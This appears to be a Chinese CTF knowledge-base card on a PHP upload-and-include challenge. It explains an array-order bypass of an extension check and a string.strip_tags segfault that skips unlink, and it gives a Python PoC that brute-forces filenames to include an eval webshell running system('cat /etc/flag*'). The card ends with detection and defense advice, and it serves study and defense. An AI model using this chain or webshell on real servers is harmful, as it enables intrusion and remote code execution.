---
id: web-php-file-inclusion-upload-unlink-skip-strip-tags-crash-array-filename-bypass
title: 上传即 unlink 的 include 题：POST file[] 数组利用 end()/[count()-1] 错位绕过扩展名校验；用 php://filter/string.strip_tags 让 file() 段错误跳过 unlink 留存上传文件，再爆破 rand(100,999) 文件名包含执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: upload-unlink-skip-strip-tags-crash-array-filename-bypass
tags:
- php
- file-inclusion
- file-upload
- unlink
- php-filter
- array-order
- crash
- brute-force
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1281
  verified_at: '2026-12-15T01:50:36+08:00'
  notes: 已对照原文核对：end()/[count()-1] 错位（file[1]=a、file[0]=b）、php://filter/string.strip_tags 触发段错误跳过 unlink、rand(100,999) 爆破、getflag.py 的 /../ 与 file[a] 变体均与原文一致；原文未实测 PHP 版本，卡内标 confidence=medium 并提出边界。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-upload-unlink-skip-strip-tags-crash-array-filename-bypass/
draft: false
kb_aliases:
- 上传后 unlink 绕过
- string.strip_tags 段错误
- end() 与 count()-1 错位
- file($_POST hello) include
- rand(100,999) 爆破
- '@<?php content check'
---

## 一句话结论

上传后立刻 `include($_POST['hello'])` 再 `unlink($new_name)` 的题里，两步要一起绕：「扩展名校验」用 POST 的 `file[1]=a`、`file[0]=b` 数组让 `end($filename)`（按插入顺序取最后赋值）与 `$filename[count($filename)-1]`（按键取值）指向不同元素从而不相等、通过校验；「unlink」用 `hello=php://filter/string.strip_tags/resource=/etc/passwd` 让 `file($_POST['hello'])` 触发 PHP 段错误，请求异常终止跳过 `unlink`，上传文件永久留存（沙箱目录），再按 `rand(100,999).ext` 爆破文件名作为 `hello` 包含执行 `@<?php ...` 载荷。

## 原理

- **题目流程（原文代码）**：`$filename = !empty($_POST['file']) ? $_POST['file'] : $_FILES['file']['name'];`（数组不 explode）；`$ext = end($filename);` `if($ext == $filename[count($filename)-1]) die("try again!!!")`；`$new_name = (string)rand(100,999).".".$ext;` `move_uploaded_file(...)`；`$_ = $_POST['hello'];` `if(@substr(file($_)[0],0,6)==='@<?php'){ if(strpos($_,$new_name)===false){ include($_); } }` `unlink($new_name);`。
- **end() 与 [count()-1] 错位**：PHP 数组 `end()` 取「最后插入」的元素，`$arr[count($arr)-1]` 是按数字键取值。传 `file[1]=a` 再 `file[0]=b`（插入顺序 1→0）时 `end()` 得 `b`，`$filename[1]` 得 `a`，两者不等 → 通过校验；$ext=b，落盘名 `rand(100,999).".b"`。
- **为什么要绕 unlink**：上传文件内容 `@<?php ...` 正常会被 include 执行，但紧接着 `unlink($new_name)` 删掉文件；且 `hello`（include 路径）不能包含 `$new_name` 字符串（`strpos($_ , $new_name) === false` 才 include）——所以直接传 `hello=<新文件名>` 会被拦，必须用别的路径表达。
- **崩溃跳过 unlink**：原文官方 wp 传 `hello=php://filter/string.strip_tags/resource=/etc/passwd`——`file()` 读取带 `string.strip_tags` 过滤器的流时触发 PHP 段错误（PHP 7.3+ 该过滤器被废弃/崩溃），脚本在 `unlink` 之前终止，本次上传的临时落盘文件（`<sandbox>/NNN.b`）被保留下来（不执行删除逻辑）。
- **爆破文件名**：留存文件名是 `rand(100,999)."b"`，空间仅 900 个；循环 `hello=<sandbox>/<i>.b`（`strpos` 检查里不含本次 new_name 即可）逐个尝试 include，命中残留文件即执行其中 `@<?php ...` 载荷（配合 POST 参数如 `s=system(...)`）。
- **其它绕法**：原文另给两种——`../` 跳出沙箱路径 或 `/.` 路径变体，让 include 路径不等于 `$new_name` 字面串也能指向同一文件；另附的 getflag.py 用 `file[a]=/../xq17.php` 使 `end()` 取到带 `../` 的路径片段、以路径穿越抵消 `rand` 前缀直接落到固定文件名 `xq17.php`（原文未展开其机制）。
- **沙箱**：`$sandbox = '/var/sandbox/' . md5("prefix" . $_SERVER['REMOTE_ADDR']);` 按 IP 分目录，爆破时需在自己的沙箱目录下进行。

## 触发条件

- PHP 上传点：`$_POST['file']`/`$_FILES['file']['name']` 进入扩展名/文件名拼接，`end()` 与 `[count()-1]` 混用做同一判断；文件名前缀含 `rand(100,999)` 之类小空间随机数。
- 上传文件内容 `@<?php ...`（首行以 `@<?php` 开头，满足 `substr(file($_)[0],0,6)==='@<?php'`）。
- 上传文件可被 include（同一请求内 include 后即 unlink），且 `hello` 可控、需 `strpos($_ , $new_name)===false`。
- PHP 版本中 `php://filter/string.strip_tags` 可导致段错误（7.3+ 常见，具体版本需测试）；沙箱目录已知或可推断。

## 利用步骤

1. 读源码确认流程与沙箱路径算法（`md5("prefix"+REMOTE_ADDR)`）。
2. 构造上传：表单字段 `file`（文件内容 `@<?php eval($_POST['s']);?>` 或 `@<?php ...`），加 `file[1]=a`、`file[0]=b` 让 `end`/`[count-1]` 错位；`hello=php://filter/string.strip_tags/resource=/etc/passwd`。
3. 重复发送几次触发段错误，跳过 `unlink`，把 `<sandbox>/NNN.b` 留在磁盘。
4. 循环 `i=100..999`：发 `hello=<sandbox>/<i>.b`（同时 POST `s=system('cat /flag');`）撞文件名，命中后 include 执行载荷返回命令输出。
5. 其它路径：`hello=.../../<name>` 或 `.../.` 变体绕过 `strpos($_ , $new_name)===false`；或按文章 getflag.py 用 `file[a]=/../xq17.php` 直接固定落盘名（原文未展开机制）。

## PoC

原文官方 wp 脚本（节选）：

```python
import requests, hashlib
target = "http://172.18.0.2/"
ip = "172.18.0.3"
path = "/var/sandbox/%s/" % hashlib.md5(("prefix"+ip).encode()).hexdigest()

files = {"file": ("x", open("1.txt","rb")), "file[1]": (None,'a'), "file[0]": (None,'b'),
         "hello": (None, "php://filter/string.strip_tags/resource=/etc/passwd")}
try:
    for i in range(10):
        requests.post(target, files=files)   # 触发 segfault，跳过 unlink
except Exception as e:
    print(e)

for i in range(0, 1000):
    files = {"file": ("x", open("1.txt","rb")), "file[1]": (None,'a'), "file[0]": (None,'b'),
             "s": (None, "system('cat /etc/flag*');"),
             "hello": (None, path + str(i) + '.b')}
    resp = requests.post(target, files=files).text
    if len(resp) > 0:
        print(resp, i); break
```

（1.txt 内容以 `@<?php` 开头，满足 `substr(file($_)[0],0,6)==='@<?php'`。）

## 变体与关联

- 崩溃留存的同类：[[web-php-file-inclusion-quoted-printable-crash-tmp-upload-persist-lfi]]（quoted-printable-encode 崩溃保留 /tmp/phpXXXXXX 临时文件再爆破包含）；本卡是用 `string.strip_tags` 崩溃跳过业务 `unlink` 留存上传文件。
- end()/count-1 数组错位的同类：[[web-generic-file-upload-php-array-end-count-order-bypass]]（ez_upload 用 `end()`+`reset().$file[count-1]` 拼名绕过白名单）；[[web-generic-file-upload-php-array-name-strstr-bypass-incremental-bruteforce]]（file[] 数组让 strstr 检查失效 + 递增名爆破）。
- 变体：`../`、`/.` 路径写法绕过 `strpos($_ , $new_name)===false`；`file[a]=/../xq17.php` 让 `end()` 取到穿越路径（原文 getflag.py）。
- 边界：`string.strip_tags` 在不同 PHP 版本行为不同（7.3 前可能不崩）；若 `unlink` 在崩溃前执行、或随机名空间大、或沙箱不可预测，该链需另找绕过。

## 检测与防御

- 上传文件不要在上传请求内 include 后立即 unlink 的脆弱模式；把上传目录移出 include 路径或直接禁止上传目录脚本执行。
- 校验扩展名/文件名时不要混用 `end()` 与 `[count()-1]`；对是否为数组做显式校验（`is_array` 拒绝），用白名单扩展名比较。
- 禁用危险的 `php://filter` 组合（`string.strip_tags` 在 PHP 7.3+ 废弃应升级 PHP）；启用 `disable_functions` 限制。
- 检测：请求体同时出现 `file[1]`/`file[0]` 数组字段与 `php://filter/string.strip_tags`；同一 IP 对 `/sandbox/<md5>/<100-999>.b` 的批量探测；PHP 段错误日志与上传目录残留的随机名文件。
